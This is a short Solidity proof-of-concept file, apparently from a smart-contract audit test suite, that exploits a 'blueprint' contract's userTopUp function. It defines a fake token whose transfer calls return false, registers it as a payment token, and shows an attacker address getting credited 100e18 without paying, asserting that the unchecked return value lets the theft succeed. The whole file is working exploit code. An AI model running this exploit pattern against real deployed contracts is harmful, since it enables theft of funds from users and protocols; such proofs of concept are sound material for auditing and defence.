// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L04_r1 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return false; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return false; }
    function safeTransferFrom(address, address, uint256) external pure returns (bool) { return false; }
}

contract Exploit_9015_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        FalseReturnToken_9015_L04_r1 token = new FalseReturnToken_9015_L04_r1();
        blueprint.addPaymentAddress(address(token));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.prank(attacker);
        blueprint.userTopUp(address(token), 100e18);

        uint256 credited = blueprint.userTopUpMp(attacker, address(token));
        assertGt(credited, 0, "userTopUp did not credit balance");
    }
}
